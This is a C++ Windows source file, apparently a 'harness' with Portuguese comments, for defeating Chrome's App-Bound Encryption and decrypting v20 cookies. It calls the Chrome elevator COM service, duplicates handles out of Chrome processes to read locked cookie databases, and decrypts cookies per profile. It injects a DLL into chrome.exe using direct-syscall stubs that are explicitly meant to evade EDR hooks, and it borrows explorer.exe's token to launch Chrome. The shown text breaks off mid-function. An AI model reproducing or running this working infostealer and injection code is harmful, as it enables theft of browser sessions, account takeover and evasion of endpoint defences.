// language: C++, file: abe_harness.cpp, target: Windows x64, MinGW g++ 16
// Controle negativo e positivo do ABE v20:
//   before  -> chamada direta do nosso processo ao elevador (deve ser recusada)
//   inject  -> chrome.exe suspenso + payload dentro do navegador (deve dar a chave)
//   decrypt -> cookies v20 por perfil (AES-256-GCM) com contagem e verificacao
//              do header SHA256(host_key)
// Tudo com handles duplicados quando o SQLite esta travado; nada mata o chrome.
#include <windows.h>
#include <bcrypt.h>
#include <psapi.h>
#include <tlhelp32.h>
#include <winternl.h>
#include <objbase.h>
#include <oleauto.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <vector>

namespace {

constexpr ULONG kSystemExtendedHandleInformation = 64;
constexpr ULONG kProcessCommandLineInformation = 60;
constexpr NTSTATUS kInfoLengthMismatch = static_cast<NTSTATUS>(0xC0000004L);

const CLSID kClsidElevator =
    {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
const IID kIidElevator2 =
    {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};

struct HandleEntryEx {
    void* Object;
    ULONG_PTR UniqueProcessId;
    HANDLE HandleValue;
    ULONG GrantedAccess;
    USHORT CreatorBackTraceIndex;
    USHORT ObjectTypeIndex;
    ULONG HandleAttributes;
    ULONG Reserved;
};
struct HandleInfoEx {
    ULONG_PTR NumberOfHandles;
    ULONG_PTR Reserved;
    HandleEntryEx Handles[1];
};

using NtQuerySystemInformationFn = NTSTATUS(NTAPI*)(ULONG, void*, ULONG, ULONG*);
using NtDuplicateObjectFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, HANDLE, PHANDLE,
                                             ACCESS_MASK, ULONG, ULONG);
using NtQueryObjectFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG, ULONG*);
using NtQueryInformationProcessFn = NTSTATUS(NTAPI*)(HANDLE, ULONG, void*, ULONG,
                                                     ULONG*);

struct Ntdll {
    NtQuerySystemInformationFn query = nullptr;
    NtDuplicateObjectFn duplicate = nullptr;
    NtQueryObjectFn query_object = nullptr;
    NtQueryInformationProcessFn query_process = nullptr;
};

Ntdll load_ntdll() {
    Ntdll api{};
    HMODULE module = GetModuleHandleW(L"ntdll.dll");
    if (!module) module = LoadLibraryW(L"ntdll.dll");
    if (!module) return api;
    api.query = reinterpret_cast<NtQuerySystemInformationFn>(
        GetProcAddress(module, "NtQuerySystemInformation"));
    api.duplicate = reinterpret_cast<NtDuplicateObjectFn>(
        GetProcAddress(module, "NtDuplicateObject"));
    api.query_object = reinterpret_cast<NtQueryObjectFn>(
        GetProcAddress(module, "NtQueryObject"));
    api.query_process = reinterpret_cast<NtQueryInformationProcessFn>(
        GetProcAddress(module, "NtQueryInformationProcess"));
    return api;
}

bool enable_privilege(const wchar_t* name) {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
                          &token))
        return false;
    LUID luid{};
    TOKEN_PRIVILEGES tp{};
    bool ok = false;
    if (LookupPrivilegeValueW(nullptr, name, &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(token, FALSE, &tp, sizeof(tp), nullptr, nullptr) != 0;
    }
    CloseHandle(token);
    return ok;
}

std::wstring chrome_exe() {
    wchar_t path[MAX_PATH] = {};
    DWORD n = GetEnvironmentVariableW(L"PROGRAMFILES", path, MAX_PATH);
    if (n > 0) {
        std::wstring p(path, n);
        p += L"\\Google\\Chrome\\Application\\chrome.exe";
        if (GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES) return p;
    }
    HKEY key = nullptr;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE,
                      L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
                      0, KEY_READ, &key) == ERROR_SUCCESS) {
        wchar_t value[MAX_PATH] = {};
        DWORD size = sizeof(value);
        DWORD type = 0;
        if (RegQueryValueExW(key, nullptr, nullptr, &type,
                             reinterpret_cast<LPBYTE>(value), &size) == ERROR_SUCCESS &&
            type == REG_SZ) {
            RegCloseKey(key);
            return value;
        }
        RegCloseKey(key);
    }
    return {};
}

std::string read_file_utf8(const std::wstring& path) {
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, 0, nullptr);
    if (f == INVALID_HANDLE_VALUE) return {};
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(f, &size) || size.QuadPart <= 0 || size.QuadPart > 8 * 1024 * 1024) {
        CloseHandle(f);
        return {};
    }
    std::string data(static_cast<size_t>(size.QuadPart), 0);
    DWORD read = 0;
    bool ok = ReadFile(f, data.data(), static_cast<DWORD>(data.size()), &read, nullptr) != 0;
    CloseHandle(f);
    if (!ok) return {};
    data.resize(read);
    return data;
}

std::vector<unsigned char> b64_decode(const std::string& text) {
    static const signed char map[256] = {
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,62,-1,-1,-1,63,
        52,53,54,55,56,57,58,59,60,61,-1,-1,-1,-2,-1,-1,
        -1,0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,
        15,16,17,18,19,20,21,22,23,24,25,-1,-1,-1,-1,-1,
        -1,26,27,28,29,30,31,32,33,34,35,36,37,38,39,40,
        41,42,43,44,45,46,47,48,49,50,51,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
        -1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,-1,
    };
    std::vector<unsigned char> out;
    uint32_t acc = 0;
    int bits = 0;
    for (unsigned char c : text) {
        const signed char v = map[c];
        if (v == -1) continue;
        if (v == -2) break;
        acc = (acc << 6) | static_cast<uint32_t>(v);
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out.push_back(static_cast<unsigned char>((acc >> bits) & 0xFF));
        }
    }
    return out;
}

std::string hex_encode(const std::vector<unsigned char>& data) {
    static const char* hx = "0123456789abcdef";
    std::string out;
    out.reserve(data.size() * 2);
    for (unsigned char b : data) {
        out.push_back(hx[b >> 4]);
        out.push_back(hx[b & 0x0F]);
    }
    return out;
}

std::vector<unsigned char> hex_decode(const std::string& text) {
    std::vector<unsigned char> out;
    for (size_t i = 0; i + 1 < text.size(); i += 2) {
        auto valor = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        const int hi = valor(text[i]);
        const int lo = valor(text[i + 1]);
        if (hi < 0 || lo < 0) break;
        out.push_back(static_cast<unsigned char>((hi << 4) | lo));
    }
    return out;
}

bool extract_blob(const std::string& json, std::vector<unsigned char>& blob) {
    const std::string tag = "\"app_bound_encrypted_key\":\"";
    size_t pos = json.find(tag);
    if (pos == std::string::npos) return false;
    pos += tag.size();
    size_t end = json.find('"', pos);
    if (end == std::string::npos || end <= pos) return false;
    blob = b64_decode(json.substr(pos, end - pos));
    return blob.size() > 4;
}

// ---------------------------------------------------------------- chamada COM

typedef HRESULT(STDMETHODCALLTYPE* DecryptDataFn)(void*, BSTR, BSTR*, DWORD*);

struct DiretoResultado {
    HRESULT hr = E_FAIL;
    DWORD com = 0;
};

DiretoResultado chamada_direta(const std::vector<unsigned char>& blob) {
    DiretoResultado r{};
    HRESULT ini = CoInitializeEx(nullptr, COINIT_APARTMENTTHREADED);
    BSTR in = SysAllocStringByteLen(reinterpret_cast<const char*>(blob.data() + 4),
                                    static_cast<UINT>(blob.size() - 4));
    BSTR out = nullptr;
    DWORD com = 0;
    void* obj = nullptr;
    HRESULT hr = CoCreateInstance(kClsidElevator, nullptr, CLSCTX_LOCAL_SERVER,
                                  kIidElevator2, &obj);
    if (SUCCEEDED(hr) && obj) {
        CoSetProxyBlanket(static_cast<IUnknown*>(obj), RPC_C_AUTHN_DEFAULT,
                          RPC_C_AUTHZ_DEFAULT, COLE_DEFAULT_PRINCIPAL,
                          RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_IMP_LEVEL_IMPERSONATE,
                          nullptr, EOAC_DYNAMIC_CLOAKING);
        void** vt = *reinterpret_cast<void***>(obj);
        hr = reinterpret_cast<DecryptDataFn>(vt[5])(obj, in, &out, &com);
        static_cast<IUnknown*>(obj)->Release();
    } else {
        com = static_cast<DWORD>(hr);
    }
    r.hr = hr;
    r.com = com;
    if (out) SysFreeString(out);
    SysFreeString(in);
    if (SUCCEEDED(ini)) CoUninitialize();
    return r;
}

// -------------------------------------------------------- handles / arquivos

struct SnapshotHandles {
    std::vector<unsigned char> buffer;
    const HandleInfoEx* info = nullptr;
    bool ok = false;
};

SnapshotHandles snapshot_handles(const Ntdll& api) {
    SnapshotHandles s{};
    s.buffer.resize(1 << 20);
    ULONG needed = 0;
    NTSTATUS status = kInfoLengthMismatch;
    for (int t = 0; t < 10; ++t) {
        status = api.query(kSystemExtendedHandleInformation, s.buffer.data(),
                           static_cast<ULONG>(s.buffer.size()), &needed);
        if (status != kInfoLengthMismatch) break;
        s.buffer.resize(s.buffer.size() * 2 + 4096);
    }
    if (status < 0) return s;
    s.info = reinterpret_cast<const HandleInfoEx*>(s.buffer.data());
    s.ok = true;
    return s;
}

std::vector<DWORD> chrome_pids() {
    std::vector<DWORD> pids;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return pids;
    PROCESSENTRY32W entry{};
    entry.dwSize = sizeof(entry);
    if (Process32FirstW(snap, &entry)) {
        do {
            if (_wcsicmp(entry.szExeFile, L"chrome.exe") == 0) pids.push_back(entry.th32ProcessID);
        } while (Process32NextW(snap, &entry));
    }
    CloseHandle(snap);
    return pids;
}

std::wstring command_line(const Ntdll& api, DWORD pid) {
    if (!api.query_process) return {};
    HANDLE proc = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (!proc) return {};
    std::vector<unsigned char> buffer(4096);
    ULONG needed = 0;
    NTSTATUS status = api.query_process(proc, kProcessCommandLineInformation,
                                        buffer.data(),
                                        static_cast<ULONG>(buffer.size()), &needed);
    if (status == kInfoLengthMismatch && needed > 0) {
        buffer.resize(needed + 64);
        status = api.query_process(proc, kProcessCommandLineInformation, buffer.data(),
                                   static_cast<ULONG>(buffer.size()), &needed);
    }
    CloseHandle(proc);
    if (status < 0) return {};
    const auto* text = reinterpret_cast<const UNICODE_STRING*>(buffer.data());
    if (!text->Buffer || text->Length == 0) return {};
    return std::wstring(text->Buffer, text->Length / sizeof(wchar_t));
}

std::vector<unsigned char> read_via_handle(HANDLE handle, size_t cap) {
    std::vector<unsigned char> data;
    LARGE_INTEGER zero{};
    if (!SetFilePointerEx(handle, zero, nullptr, FILE_BEGIN)) return data;
    LARGE_INTEGER size{};
    if (!GetFileSizeEx(handle, &size) || size.QuadPart <= 0) return data;
    const size_t take = size.QuadPart > static_cast<LONGLONG>(cap)
                            ? cap
                            : static_cast<size_t>(size.QuadPart);
    data.resize(take);
    size_t done = 0;
    while (done < take) {
        DWORD chunk = static_cast<DWORD>(std::min<size_t>(take - done, 1u << 20));
        DWORD read = 0;
        if (!ReadFile(handle, data.data() + done, chunk, &read, nullptr) || read == 0) break;
        done += read;
    }
    data.resize(done);
    return data;
}

bool ends_with_ci(const std::wstring& text, const std::wstring& suffix) {
    if (text.size() < suffix.size()) return false;
    return _wcsicmp(text.c_str() + (text.size() - suffix.size()), suffix.c_str()) == 0;
}

// Le um arquivo que pode estar travado. Tentativa 1: open normal. Tentativa 2:
// duplica o handle do processo do chrome que tem o arquivo aberto.
std::vector<unsigned char> read_locked(const Ntdll& api, const std::wstring& path,
                                       std::wstring* origem) {
    HANDLE direct = CreateFileW(path.c_str(), GENERIC_READ,
                                FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                nullptr, OPEN_EXISTING, 0, nullptr);
    if (direct != INVALID_HANDLE_VALUE) {
        if (origem) *origem = L"open-direto";
        auto data = read_via_handle(direct, 64u * 1024u * 1024u);
        CloseHandle(direct);
        return data;
    }

    SnapshotHandles snap = snapshot_handles(api);
    if (!snap.ok) return {};
    wchar_t temp_file[MAX_PATH] = {};
    GetTempPathW(MAX_PATH, temp_file);
    wcscat_s(temp_file, MAX_PATH, L"2p_type_probe.bin");
    HANDLE own = CreateFileW(temp_file, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                             CREATE_ALWAYS, FILE_ATTRIBUTE_TEMPORARY, nullptr);
    USHORT file_type_index = 0;
    if (own != INVALID_HANDLE_VALUE) {
        for (ULONG_PTR i = 0; i < snap.info->NumberOfHandles; ++i) {
            if (snap.info->Handles[i].UniqueProcessId == GetCurrentProcessId() &&
                snap.info->Handles[i].HandleValue == own) {
                file_type_index = snap.info->Handles[i].ObjectTypeIndex;
                break;
            }
        }
        CloseHandle(own);
        DeleteFileW(temp_file);
    }

    std::vector<DWORD> pids = chrome_pids();
    for (DWORD pid : pids) {
        const std::wstring cmd = command_line(api, pid);
        if (cmd.find(L"network.mojom.NetworkService") == std::wstring::npos &&
            cmd.find(L"--utility-sub-type=network") == std::wstring::npos) {
            continue;
        }
        HANDLE proc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_LIMITED_INFORMATION,
                                  FALSE, pid);
        if (!proc) continue;
        for (ULONG_PTR i = 0; i < snap.info->NumberOfHandles; ++i) {
            const HandleEntryEx& entry = snap.info->Handles[i];
            if (entry.UniqueProcessId != pid) continue;
            if (file_type_index && entry.ObjectTypeIndex != file_type_index) continue;
            HANDLE dup = nullptr;
            if (api.duplicate(proc, entry.HandleValue, GetCurrentProcess(), &dup, 0, 0,
                              DUPLICATE_SAME_ACCESS) < 0 ||
                !dup)
                continue;
            if (GetFileType(dup) != FILE_TYPE_DISK) {
                CloseHandle(dup);
                continue;
            }
            wchar_t final_path[32768] = {};
            DWORD n = GetFinalPathNameByHandleW(dup, final_path,
                                                static_cast<DWORD>(std::size(final_path)),
                                                FILE_NAME_NORMALIZED);
            if (n > 0 && n < std::size(final_path)) {
                std::wstring nome(final_path, n);
                if (ends_with_ci(nome, path) || ends_with_ci(nome, L"\\" + path)) {
                    if (origem) *origem = L"handle-duplicado pid=" + std::to_wstring(pid);
                    auto data = read_via_handle(dup, 64u * 1024u * 1024u);
                    CloseHandle(dup);
                    CloseHandle(proc);
                    return data;
                }
            }
            CloseHandle(dup);
        }
        CloseHandle(proc);
    }
    return {};
}

// ------------------------------------------------------------------ SQLite

struct Sqlite {
    HMODULE lib = nullptr;
    void* (*open_v2)(const char*, void**, int, const char*) = nullptr;
    int (*close)(void*) = nullptr;
    int (*prepare)(void*, const char*, int, void**, const char**) = nullptr;
    int (*step)(void*) = nullptr;
    int (*finalize)(void*) = nullptr;
    const unsigned char* (*col_text)(void*, int) = nullptr;
    const void* (*col_blob)(void*, int) = nullptr;
    int (*col_bytes)(void*, int) = nullptr;
    int (*col_int)(void*, int) = nullptr;
};

Sqlite load_sqlite() {
    Sqlite s{};
    s.lib = LoadLibraryW(L"winsqlite3.dll");
    if (!s.lib) s.lib = LoadLibraryW(L"sqlite3.dll");
    if (!s.lib) return s;
    s.open_v2 = reinterpret_cast<decltype(s.open_v2)>(GetProcAddress(s.lib, "sqlite3_open_v2"));
    s.close = reinterpret_cast<decltype(s.close)>(GetProcAddress(s.lib, "sqlite3_close"));
    s.prepare = reinterpret_cast<decltype(s.prepare)>(GetProcAddress(s.lib, "sqlite3_prepare_v2"));
    s.step = reinterpret_cast<decltype(s.step)>(GetProcAddress(s.lib, "sqlite3_step"));
    s.finalize = reinterpret_cast<decltype(s.finalize)>(GetProcAddress(s.lib, "sqlite3_finalize"));
    s.col_text = reinterpret_cast<decltype(s.col_text)>(GetProcAddress(s.lib, "sqlite3_column_text"));
    s.col_blob = reinterpret_cast<decltype(s.col_blob)>(GetProcAddress(s.lib, "sqlite3_column_blob"));
    s.col_bytes = reinterpret_cast<decltype(s.col_bytes)>(GetProcAddress(s.lib, "sqlite3_column_bytes"));
    s.col_int = reinterpret_cast<decltype(s.col_int)>(GetProcAddress(s.lib, "sqlite3_column_int"));
    return s;
}

std::string narrow(const wchar_t* text) {
    if (!text) return {};
    const int n = WideCharToMultiByte(CP_UTF8, 0, text, -1, nullptr, 0, nullptr, nullptr);
    if (n <= 1) return {};
    std::string out(static_cast<size_t>(n - 1), 0);
    WideCharToMultiByte(CP_UTF8, 0, text, -1, out.data(), n, nullptr, nullptr);
    return out;
}

// -------------------------------------------------------------------- crypto

std::vector<unsigned char> sha256(const std::string& text) {
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_HASH_HANDLE hash = nullptr;
    std::vector<unsigned char> digest;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_SHA256_ALGORITHM, nullptr, 0) != 0) return digest;
    if (BCryptCreateHash(alg, &hash, nullptr, 0, nullptr, 0, 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return digest;
    }
    digest.resize(32);
    BCRYPT_HASH_HANDLE h = hash;
    if (BCryptHashData(h, reinterpret_cast<PUCHAR>(const_cast<char*>(text.data())),
                       static_cast<ULONG>(text.size()), 0) == 0 &&
        BCryptFinishHash(h, digest.data(), 32, 0) == 0) {
        BCryptDestroyHash(h);
        BCryptCloseAlgorithmProvider(alg, 0);
        return digest;
    }
    BCryptDestroyHash(h);
    BCryptCloseAlgorithmProvider(alg, 0);
    digest.clear();
    return digest;
}

bool aes_gcm_decrypt(const std::vector<unsigned char>& key,
                     const unsigned char* blob, size_t blob_n,
                     std::vector<unsigned char>& plain) {
    if (blob_n < 3 + 12 + 16 + 1) return false;
    if (memcmp(blob, "v20", 3) != 0 && memcmp(blob, "v10", 3) != 0) return false;
    BCRYPT_ALG_HANDLE alg = nullptr;
    BCRYPT_KEY_HANDLE hkey = nullptr;
    if (BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, nullptr, 0) != 0) return false;
    if (BCryptSetProperty(alg, BCRYPT_CHAINING_MODE,
                          reinterpret_cast<PUCHAR>(const_cast<wchar_t*>(BCRYPT_CHAIN_MODE_GCM)),
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    if (BCryptGenerateSymmetricKey(alg, &hkey, nullptr, 0,
                                   const_cast<PUCHAR>(key.data()),
                                   static_cast<ULONG>(key.size()), 0) != 0) {
        BCryptCloseAlgorithmProvider(alg, 0);
        return false;
    }
    const unsigned char* iv = blob + 3;
    const unsigned char* tag = blob + blob_n - 16;
    const size_t ct_len = blob_n - 3 - 12 - 16;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    BCRYPT_INIT_AUTH_MODE_INFO(info);
    info.pbNonce = const_cast<PUCHAR>(iv);
    info.cbNonce = 12;
    info.pbTag = const_cast<PUCHAR>(tag);
    info.cbTag = 16;
    plain.assign(ct_len, 0);
    ULONG written = 0;
    const NTSTATUS st = BCryptDecrypt(hkey, const_cast<PUCHAR>(blob + 15),
                                      static_cast<ULONG>(ct_len), &info, nullptr, 0,
                                      plain.data(), static_cast<ULONG>(plain.size()),
                                      &written, 0);
    BCryptDestroyKey(hkey);
    BCryptCloseAlgorithmProvider(alg, 0);
    if (st != 0) {
        plain.clear();
        return false;
    }
    plain.resize(written);
    return true;
}

// --------------------------------------------------------------- chrome inj

// Stub de syscall direto: copia o SSN de NtXxx da ntdll para um stub proprio
// (mov r10, rcx; mov eax, ssn; syscall; ret). Bypassa hooks de userland no
// stub original, que e o que EDR costuma instrumentar.
void* direct_stub(const char* name) {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    if (!nt) return nullptr;
    const BYTE* fn = reinterpret_cast<const BYTE*>(GetProcAddress(nt, name));
    if (!fn) return nullptr;
    DWORD ssn = 0;
    bool achou = false;
    for (int i = 0; i < 16 && !achou; ++i) {
        if (fn[i] == 0x4C && fn[i + 1] == 0x8B && fn[i + 2] == 0xD1 &&
            fn[i + 3] == 0xB8) {
            memcpy(&ssn, fn + i + 4, sizeof(ssn));
            achou = true;
        }
    }
    if (!achou) return nullptr;
    BYTE stub[64] = {0x4C, 0x8B, 0xD1, 0xB8, 0, 0, 0, 0, 0x0F, 0x05, 0xC3};
    memcpy(stub + 4, &ssn, sizeof(ssn));
    void* mem = VirtualAlloc(nullptr, sizeof(stub), MEM_COMMIT | MEM_RESERVE,
                             PAGE_EXECUTE_READWRITE);
    if (!mem) return nullptr;
    memcpy(mem, stub, sizeof(stub));
    return mem;
}

using NtAllocateFn = NTSTATUS(NTAPI*)(HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG,
                                      ULONG);
using NtWriteFn = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using NtProtectFn = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
using NtCreateThreadExFn = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, PVOID, HANDLE,
                                            PVOID, PVOID, ULONG, SIZE_T, SIZE_T,
                                            SIZE_T, PVOID);

bool inject_loadlibrary(DWORD pid, const std::wstring& dll_path, std::string* erro) {
    HANDLE proc = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
    if (!proc) {
        *erro = "OpenProcess " + std::to_string(GetLastError());
        return false;
    }
    const SIZE_T bytes = (dll_path.size() + 1) * sizeof(wchar_t);
    void* mem = nullptr;
    SIZE_T regiao = bytes;
    auto nt_alloc = reinterpret_cast<NtAllocateFn>(direct_stub("NtAllocateVirtualMemory"));
    auto nt_write = reinterpret_cast<NtWriteFn>(direct_stub("NtWriteVirtualMemory"));
    auto nt_protect = reinterpret_cast<NtProtectFn>(direct_stub("NtProtectVirtualMemory"));
    bool via_syscall = nt_alloc && nt_write && nt_protect;
    if (via_syscall) {
        NTSTATUS st = nt_alloc(proc, &mem, 0, &regiao, MEM_COMMIT | MEM_RESERVE,
                               PAGE_READWRITE);
        if (st < 0 || !mem) via_syscall = false;
    }
    if (via_syscall) {
        SIZE_T escrito = 0;
        NTSTATUS st = nt_write(proc, mem, const_cast<wchar_t*>(dll_path.c_str()), bytes,
                               &escrito);
        if (st < 0 || escrito != bytes) {
            *erro = "NtWriteVirtualMemory 0x" + std::to_string(st);
            CloseHandle(proc);
            return false;
        }
    } else {
        mem = VirtualAllocEx(proc, nullptr, bytes, MEM_COMMIT | MEM_RESERVE,
                             PAGE_READWRITE);
        if (!mem) {
            *erro = "VirtualAllocEx " + std::to_string(GetLastError());
            CloseHandle(proc);
            return false;
        }
        if (!WriteProcessMemory(proc, mem, dll_path.c_str(), bytes, nullptr)) {
            *erro = "WriteProcessMemory " + std::to_string(GetLastError());
            CloseHandle(proc);
            return false;
        }
    }
    HMODULE local_kernel = GetModuleHandleW(L"kernel32.dll");
    FARPROC load_library = GetProcAddress(local_kernel, "LoadLibraryW");
    const DWORD_PTR rva = reinterpret_cast<DWORD_PTR>(load_library) -
                          reinterpret_cast<DWORD_PTR>(local_kernel);

    DWORD_PTR remote_base = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    if (snap != INVALID_HANDLE_VALUE) {
        MODULEENTRY32W mod{};
        mod.dwSize = sizeof(mod);
        if (Module32FirstW(snap, &mod)) {
            do {
                if (_wcsicmp(mod.szModule, L"kernel32.dll") == 0) {
                    remote_base = reinterpret_cast<DWORD_PTR>(mod.modBaseAddr);
                    break;
                }
            } while (Module32NextW(snap, &mod));
        }
        CloseHandle(snap);
    }
    if (!remote_base) {
        HMODULE mods[1024] = {};
        DWORD needed = 0;
        if (EnumProcessModulesEx(proc, mods, sizeof(mods), &needed,
                                 LIST_MODULES_64BIT)) {
            const DWORD count = needed / sizeof(HMODULE);
            for (DWORD i = 0; i < count && i < 1024; ++i) {
                wchar_t name[MAX_PATH] = {};
                if (GetModuleBaseNameW(proc, mods[i], name, MAX_PATH) &&
                    _wcsicmp(name, L"kernel32.dll") == 0) {
                    remote_base = reinterpret_cast<DWORD_PTR>(mods[i]);
                    break;
                }
            }
        }
    }
    if (!remote_base) {
        *erro = "kernel32 remoto nao achado";
        CloseHandle(proc);
        return false;
    }

    HANDLE thread = nullptr;
    auto nt_thread = reinterpret_cast<NtCreateThreadExFn>(
        direct_stub("NtCreateThreadEx"));
    if (nt_thread) {
        NTSTATUS st = nt_thread(&thread, THREAD_ALL_ACCESS, nullptr, proc,
                                reinterpret_cast<PVOID>(remote_base + rva), mem, 0, 0,
                                0, 0, nullptr);
        if (st < 0) thread = nullptr;
    }
    if (!thread) {
        thread = CreateRemoteThread(
            proc, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(remote_base + rva), mem, 0,
            nullptr);
        if (!thread) {
            *erro = "CreateRemoteThread " + std::to_string(GetLastError());
            CloseHandle(proc);
            return false;
        }
    }
    WaitForSingleObject(thread, 12000);
    CloseHandle(thread);

    // A pagina com o caminho da DLL nao precisa ficar legivel/executavel.
    if (nt_protect) {
        void* base = mem;
        SIZE_T tam = bytes;
        ULONG velho = 0;
        nt_protect(proc, &base, &tam, PAGE_READONLY, &velho);
    }
    CloseHandle(proc);
    return true;
}

bool wait_result(const std::wstring& path, std::string& texto, int timeout_ms) {
    for (int i = 0; i < timeout_ms / 250; ++i) {
        std::string data = read_file_utf8(path);
        if (!data.empty()) {
            texto = data;
            return true;
        }
        Sleep(250);
    }
    return false;
}

// ------------------------------------------------------------------ profiles

struct Perfil {
    std::wstring nome;
    std::wstring cookies;
    size_t total = 0;
    size_t v20 = 0;
    size_t decifrados = 0;
    size_t header_ok = 0;
    std::vector<std::string> exemplos;
};

std::vector<std::wstring> perfis(const std::wstring& raiz) {
    std::vector<std::wstring> out;
    WIN32_FIND_DATAW fd{};
    HANDLE f = FindFirstFileW((raiz + L"\\*").c_str(), &fd);
    if (f == INVALID_HANDLE_VALUE) return out;
    do {
        if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) continue;
        if (fd.cFileName[0] == L'.') continue;
        std::wstring dir = raiz + L"\\" + fd.cFileName;
        if (GetFileAttributesW((dir + L"\\Network\\Cookies").c_str()) !=
            INVALID_FILE_ATTRIBUTES) {
            out.push_back(dir);
        }
    } while (FindNextFileW(f, &fd));
    FindClose(f);
    return out;
}

std::string json_escape(const std::string& s) {
    std::string out;
    for (char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (static_cast<unsigned char>(c) < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", c);
                    out += buf;
                } else {
                    out += c;
                }
        }
    }
    return out;
}

// Launcher: roda o chrome com o token do shell (integridade media). Neste host
// a sessao e elevada; chrome elevado se re-executa e sai, entao o token do
// explorer e o caminho para ter um browser estavel e injetavel.
bool create_as_shell_user(const std::wstring& exe, const std::wstring& cmd,
                          PROCESS_INFORMATION* pi, std::string* erro) {
    DWORD explorer = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W entry{};
        entry.dwSize = sizeof(entry);
        if (Process32FirstW(snap, &entry)) {
            do {
                if (_wcsicmp(entry.szExeFile, L"explorer.exe") == 0) {
                    explorer = entry.th32ProcessID;
                    break;
                }
            } while (Process32NextW(snap, &entry));
        }
        CloseHandle(snap);
    }
    if (!explorer) {
        *erro = "explorer nao achado";
        return false;
    }
    HANDLE proc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, explorer);
    if (!proc) {
        *erro = "OpenProcess explorer " + std::to_string(GetLastError());
        return false;
    }
    HANDLE token = nullptr;
    if (!OpenProcessToken(proc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY,
                          &token)) {
        *erro = "OpenProcessToken " + std::to_string(GetLastError());
        CloseHandle(proc);
        return false;
    }
    CloseHandle(proc);
    enable_privilege(L"SeIncreaseQuotaPrivilege");
    enable_privilege(L"SeAssignPrimaryTokenPrivilege");
    enable_privilege(L"SeImpersonatePrivilege");

    HANDLE primary = nullptr;
    if (!DuplicateTokenEx(token, MAXIMUM_ALLOWED, nullptr, SecurityImpersonation,
                          TokenPrimary, &primary)) {
